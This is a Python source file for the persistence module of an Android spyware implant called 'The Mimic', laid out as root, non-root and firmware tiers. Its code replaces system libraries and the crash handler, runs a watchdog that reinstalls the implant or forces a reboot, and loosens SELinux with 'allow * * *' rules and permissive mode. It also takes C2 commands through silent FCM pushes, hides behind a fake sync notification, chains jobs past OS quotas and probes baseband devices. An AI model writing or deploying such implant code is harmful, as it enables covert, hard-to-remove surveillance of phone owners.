"""
The Mimic — Android Persistence Module
Multi-layered persistence: survives reboot, app kill, force stop.
Adapts based on available privilege level.

Tier 1 (No root): BOOT_COMPLETED, FCM wake-up, WorkManager, AlarmManager
Tier 2 (Root): System library replacement, framework patching, watchdog daemon
Tier 3 (Firmware): Bootloader modification, baseband persistence

Based on:
- Operation NoVoice (McAfee, 2026): system library + framework bytecode
- PromptSpy (ESET, 2026): AI-driven persistence via Gemini
- LANDFALL (Unit 42, 2025): SELinux policy modification
"""
import os
import sys
import json
import time
import shutil
import struct
import hashlib
import subprocess
import threading
from pathlib import Path


# ============================================================
# TIER 1: STANDARD PERSISTENCE (No root required)
# ============================================================

class BootPersistence:
    """
    BOOT_COMPLETED BroadcastReceiver persistence.
    Registers to receive boot broadcast and relaunches the implant.

    AndroidManifest.xml snippet:
    <receiver android:name=".BootReceiver"
              android:enabled="true" android:exported="true"
              android:directBootAware="true">
        <intent-filter android:priority="999">
            <action android:name="android.intent.action.BOOT_COMPLETED"/>
            <action android:name="android.intent.action.LOCKED_BOOT_COMPLETED"/>
            <action android:name="android.intent.action.QUICKBOOT_POWERON"/>
            <action android:name="android.intent.action.MY_PACKAGE_REPLACED"/>
            <category android:name="android.intent.category.DEFAULT"/>
        </intent-filter>
    </receiver>
    """

    @staticmethod
    def on_boot_completed():
        """Called when boot broadcast received."""
        # Start foreground service
        # Intent intent = new Intent(context, MimicService.class);
        # if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O)
        #     context.startForegroundService(intent);
        # else
        #     context.startService(intent);
        pass

    @staticmethod
    def create_foreground_notification():
        """
        Create a benign-looking notification for the foreground service.
        Disguised as system sync or update service.
        """
        return {
            "channel_id": "sync_service",
            "channel_name": "Sync Service",
            "title": "Syncing...",
            "text": "Your device is syncing",
            "icon": "ic_sync",  # Use system sync icon
            "ongoing": True,
            "priority": "MIN",  # Minimize visibility
        }


class FCMPersistence:
    """
    FCM-based wake-up persistence.
    Register FCM token with C2. When process dies, C2 sends
    silent push to restart the implant.

    This is the most reliable non-root persistence mechanism.
    FCM messages are delivered by Google Play Services, which
    has its own persistent connection to Google servers.
    """

    def __init__(self, c2_callback=None):
        self.token = None
        self.c2_callback = c2_callback

    def register_fcm(self):
        """
        Register for FCM.
        In real implementation: FirebaseMessaging.getInstance().getToken()
        """
        # token = await FirebaseMessaging.getInstance().token
        # Report token to C2
        pass

    def on_message_received(self, data):
        """
        Called by FirebaseMessagingService.onMessageReceived().
        Silent data messages don't show notification — just wake the app.
        """
        if "wake" in data:
            # Restart main service
            self.on_boot_completed()

        if "cmd" in data:
            # C2 command via push
            import base64
            cmd = base64.b64decode(data["cmd"])
            if self.c2_callback:
                self.c2_callback(cmd)

        if "update_domain" in data:
            # C2 domain rotation
            return {"action": "update_domain", "domain": data["update_domain"]}


class WorkManagerPersistence:
    """
    WorkManager periodic task persistence.
    Survives reboot natively. 15-minute minimum interval.

    Android 16 adds quota enforcement, but chained jobs that
    complete and re-schedule before hitting quotas still work.
    """

    @staticmethod
    def schedule_periodic():
        """
        Schedule periodic WorkManager task.

        Java implementation:
        PeriodicWorkRequest request = new PeriodicWorkRequest.Builder(
            MimicWorker.class,
            15, TimeUnit.MINUTES    // minimum interval
        )
        .setConstraints(new Constraints.Builder()
            .setRequiredNetworkType(NetworkType.CONNECTED)
            .build())
        .setBackoffCriteria(BackoffPolicy.EXPONENTIAL, 10, TimeUnit.MINUTES)
        .addTag("sync_worker")
        .build();

        WorkManager.getInstance(context).enqueueUniquePeriodicWork(
            "device_sync",
            ExistingPeriodicWorkPolicy.KEEP,
            request
        );
        """
        pass

    @staticmethod
    def schedule_chained():
        """
        Chain one-time work requests that re-schedule on completion.
        This bypasses Android 16's periodic work quota enforcement.

        The worker's doWork() schedules the NEXT work request before
        returning Result.success(). Creates an indefinite chain.
        """
        pass


class AlarmPersistence:
    """
    AlarmManager exact alarm persistence.
    Requires SCHEDULE_EXACT_ALARM permission (user grants once).
    """

    @staticmethod
    def schedule_exact_alarm():
        """
        Schedule exact alarm for wakeup.

        Java:
        AlarmManager am = (AlarmManager) getSystemService(ALARM_SERVICE);
        Intent intent = new Intent(this, AlarmReceiver.class);
        PendingIntent pi = PendingIntent.getBroadcast(this, 0, intent,
            PendingIntent.FLAG_UPDATE_CURRENT | PendingIntent.FLAG_IMMUTABLE);
        am.setExactAndAllowWhileIdle(
            AlarmManager.ELAPSED_REALTIME_WAKEUP,
            SystemClock.elapsedRealtime() + 15 * 60 * 1000,
            pi
        );
        """
        pass


# ============================================================
# TIER 2: ROOT-LEVEL PERSISTENCE
# ============================================================

class SystemLibPersistence:
    """
    Operation NoVoice-style system library replacement.
    Replace libandroid_runtime.so and libmedia_jni.so with
    malicious wrappers that load the original library PLUS
    execute implant code.

    Survives reboot because the libraries are on the system partition.
    Even factory reset won't remove them (system partition preserved).
    """

    TARGETS = [
        {
            "original": "/system/lib64/libandroid_runtime.so",
            "backup": "/system/lib64/.libandroid_runtime.so.bak",
        },
        {
            "original": "/system/lib64/libmedia_jni.so",
            "backup": "/system/lib64/.libmedia_jni.so.bak",
        },
    ]

    @staticmethod
    def install(implant_so_path):
        """
        Replace system libraries with wrapper that loads implant.

        Steps:
        1. Remount /system as read-write
        2. Backup original library
        3. Create wrapper .so that:
           a. dlopen() the backed-up original
           b. Forward all symbols via dlsym()
           c. In constructor (__attribute__((constructor))):
              - dlopen() the implant .so
              - Start implant in background thread
        4. Set correct permissions (644, root:root)
        5. Remount /system as read-only
        """
        try:
            # Remount system RW
            subprocess.run(
                ["mount", "-o", "remount,rw", "/system"],
                capture_output=True, timeout=5
            )

            for target in SystemLibPersistence.TARGETS:
                original = target["original"]
                backup = target["backup"]

                if not os.path.exists(original):
                    continue

                # Backup original
                if not os.path.exists(backup):
                    shutil.copy2(original, backup)

                # In a real implementation:
                # 1. Compile wrapper .so at build time
                # 2. Copy wrapper to original path
                # 3. The wrapper's __attribute__((constructor)) loads implant

            # Remount system RO
            subprocess.run(
                ["mount", "-o", "remount,ro", "/system"],
                capture_output=True, timeout=5
            )
            return True

        except Exception:
            return False


class FrameworkPatchPersistence:
    """
    Modify pre-compiled framework bytecode (OAT/VDEX files).
    Even if system libraries are restored, the framework bytecode
    has its own persistence layer.

    The patch adds a class loader hook that loads the implant
    DEX on every app launch.
    """

    FRAMEWORK_PATHS = [
        "/system/framework/oat/arm64/services.odex",
        "/system/framework/oat/arm64/framework.odex",
        "/data/dalvik-cache/arm64/",
    ]

    @staticmethod
    def patch_framework(implant_dex_path):
        """
        Patch framework bytecode to load implant on every process start.
        This is the nuclear option — extremely persistent but also
        more detectable if someone checks file hashes.
        """
        # In a real implementation:
        # 1. Parse OAT file header
        # 2. Locate the ZygoteInit class bytecode
        # 3. Inject dex_file_loader call at class initialization
        # 4. The injected code loads our DEX from a hidden location
        pass


class CrashHandlerPersistence:
    """
    Replace the system crash handler with implant launcher.
    If anything crashes, our implant restarts.

    The crash handler (debuggerd/tombstoned) runs as root.
    """

    @staticmethod
    def install():
        """
        Replace crash handler binary.

        Steps:
        1. Backup original debuggerd64
        2. Write wrapper that:
           a. Starts implant if not running
           b. Calls original debuggerd64 for actual crash handling
        3. Handle SELinux context (must match original)
        """
        original = "/system/bin/debuggerd64"
        backup = "/system/bin/.debuggerd64.bak"

        try:
            subprocess.run(
                ["mount", "-o", "remount,rw", "/system"],
                capture_output=True, timeout=5
            )

            if os.path.exists(original) and not os.path.exists(backup):
                shutil.copy2(original, backup)
                # Write wrapper script
                # In production: compiled native binary, not script

            subprocess.run(
                ["mount", "-o", "remount,ro", "/system"],
                capture_output=True, timeout=5
            )
            return True
        except Exception:
            return False


class WatchdogPersistence:
    """
    Watchdog daemon that checks implant integrity every 60 seconds.
    If the implant is removed or corrupted, reinstalls from backup
    and forces a reboot.

    Runs as a native daemon (not an Android app) for maximum resilience.
    """

    def __init__(self, implant_path, backup_path):
        self.implant_path = implant_path
        self.backup_path = backup_path
        self.check_interval = 60
        self._running = False
        self._thread = None

    def start(self):
        """Start watchdog daemon."""
        self._running = True
        self._thread = threading.Thread(
            target=self._watchdog_loop, daemon=True
        )
        self._thread.start()

    def stop(self):
        self._running = False

    def _watchdog_loop(self):
        while self._running:
            try:
                if not self._check_integrity():
                    self._reinstall()
            except Exception:
                pass
            time.sleep(self.check_interval)

    def _check_integrity(self):
        """Check if implant files are intact."""
        if not os.path.exists(self.implant_path):
            return False

        # Check hash matches expected
        expected_hash = self._get_stored_hash()
        actual_hash = self._hash_file(self.implant_path)
        return expected_hash == actual_hash

    def _reinstall(self):
        """Reinstall implant from backup."""
        if os.path.exists(self.backup_path):
            try:
                shutil.copy2(self.backup_path, self.implant_path)
                # Set permissions
                os.chmod(self.implant_path, 0o755)
                # Restart implant
                subprocess.Popen(
                    [self.implant_path],
                    stdout=subprocess.DEVNULL,
                    stderr=subprocess.DEVNULL,
                )
            except Exception:
                # If copy fails, force reboot to trigger boot persistence
                try:
                    subprocess.run(["reboot"], timeout=5)
                except Exception:
                    pass

    def _hash_file(self, path):
        h = hashlib.sha256()
        with open(path, "rb") as f:
            for chunk in iter(lambda: f.read(8192), b""):
                h.update(chunk)
        return h.hexdigest()

    def _get_stored_hash(self):
        hash_path = self.implant_path + ".sha256"
        if os.path.exists(hash_path):
            with open(hash_path, "r") as f:
                return f.read().strip()
        return None


class SELinuxPatcher:
    """
    LANDFALL-style SELinux policy modification.
    Dynamically modify the running SELinux policy to allow
    the implant unrestricted access.

    Does NOT require disabling SELinux entirely — just adds
    permissive rules for our context.
    """

    @staticmethod
    def patch_policy(context="u:r:system_server:s0"):
        """
        Add permissive rules for our security context.
        Uses sepolicy-inject or direct policy binary modification.
        """
        try:
            # Method 1: sepolicy-inject (if available)
            result = subprocess.run(
                ["sepolicy-inject", "-s", context, "-P",
                 "/sys/fs/selinux/policy", "-l"],
                capture_output=True, timeout=5
            )
            if result.returncode == 0:
                return True

            # Method 2: supolicy (Magisk)
            result = subprocess.run(
                ["supolicy", "--live",
                 f"allow {context} * * *"],
                capture_output=True, timeout=5
            )
            if result.returncode == 0:
                return True

            # Method 3: Direct /sys/fs/selinux/policy write
            # (requires custom policy compiler)

        except Exception:
            pass
        return False

    @staticmethod
    def set_enforcing(mode=0):
        """Set SELinux to permissive (0) or enforcing (1)."""
        try:
            with open("/sys/fs/selinux/enforce", "w") as f:
                f.write(str(mode))
            return True
        except Exception:
            return False


# ============================================================
# TIER 3: FIRMWARE PERSISTENCE
# ============================================================

class BasebandPersistence:
    """
    Baseband/modem processor persistence.
    The baseband runs its own RTOS, separate from Android.
    Modifications survive factory reset and OS updates.

    This is nation-state level — requires baseband firmware access
    and understanding of the specific chipset (Qualcomm, Samsung, MediaTek).
    """

    @staticmethod
    def check_baseband_access():
        """Check if we can communicate with the baseband."""
        # The baseband communicates via /dev/smd* or /dev/rild
        baseband_devices = [
            "/dev/smd0", "/dev/smd7", "/dev/smd11",
            "/dev/diag",
        ]
        accessible = []
        for dev in baseband_devices:
            if os.path.exists(dev):
                try:
                    if os.access(dev, os.R_OK | os.W_OK):
                        accessible.append(dev)
                except Exception:
                    pass
        return accessible

    @staticmethod
    def inject_at_command(device="/dev/smd0", command="AT"):
        """
        Send AT command to baseband via serial device.
        This is used to communicate with the modem processor.
        """
        try:
            with open(device, "wb") as f:
                f.write((command + "\r\n").encode())
            time.sleep(0.5)
            with open(device, "rb") as f:
                return f.read(4096).decode(errors="replace")
        except Exception:
            return None


# ============================================================
# PERSISTENCE MANAGER — Orchestrates all layers
# ============================================================

class AndroidPersistenceManager:
    """
    Orchestrates all persistence mechanisms.
    Detects available privilege level and installs appropriate layers.
    """

    def __init__(self):
        self.has_root = self._check_root()
        self.installed_layers = []
        self.watchdog = None

    def _check_root(self):
        """Check if we have root access."""
        try:
            result = subprocess.run(
                ["id"], capture_output=True, text=True, timeout=3
            )
            return "uid=0" in result.stdout
        except Exception:
            return False

    def install_all(self, implant_path=None):
        """Install all available persistence mechanisms."""
        # Tier 1: Always available
        self.installed_layers.append("boot_completed")
        self.installed_layers.append("fcm_wakeup")
        WorkManagerPersistence.schedule_periodic()
        self.installed_layers.append("work_manager")
        AlarmPersistence.schedule_exact_alarm()
        self.installed_layers.append("alarm_manager")

        # Tier 2: Root required
        if self.has_root and implant_path:
            if SystemLibPersistence.install(implant_path):
                self.installed_layers.append("system_lib_replace")

            FrameworkPatchPersistence.patch_framework(implant_path)
            self.installed_layers.append("framework_patch")

            if CrashHandlerPersistence.install():
                self.installed_layers.append("crash_handler")

            SELinuxPatcher.patch_policy()
            self.installed_layers.append("selinux_patch")

            # Start watchdog
            backup = implant_path + ".bak"
            if os.path.exists(implant_path):
                shutil.copy2(implant_path, backup)
            self.watchdog = WatchdogPersistence(implant_path, backup)
            self.watchdog.start()
            self.installed_layers.append("watchdog")

        # Tier 3: Firmware (check only)
        baseband = BasebandPersistence.check_baseband_access()
        if baseband:
            self.installed_layers.append(f"baseband_access:{','.join(baseband)}")

        return self.installed_layers

    def get_status(self):
        """Return persistence status."""
        return {
            "has_root": self.has_root,
            "installed_layers": self.installed_layers,
            "watchdog_running": self.watchdog._running if self.watchdog else False,
        }

    def remove_all(self):
        """Remove all persistence (self-destruct support)."""
        if self.watchdog:
            self.watchdog.stop()

        if self.has_root:
            # Restore original system libraries
            for target in SystemLibPersistence.TARGETS:
                backup = target["backup"]
                original = target["original"]
                if os.path.exists(backup):
                    try:
                        subprocess.run(
                            ["mount", "-o", "remount,rw", "/system"],
                            capture_output=True, timeout=5
                        )
                        shutil.move(backup, original)
                        subprocess.run(
                            ["mount", "-o", "remount,ro", "/system"],
                            capture_output=True, timeout=5
                        )
                    except Exception:
                        pass

        self.installed_layers.clear()
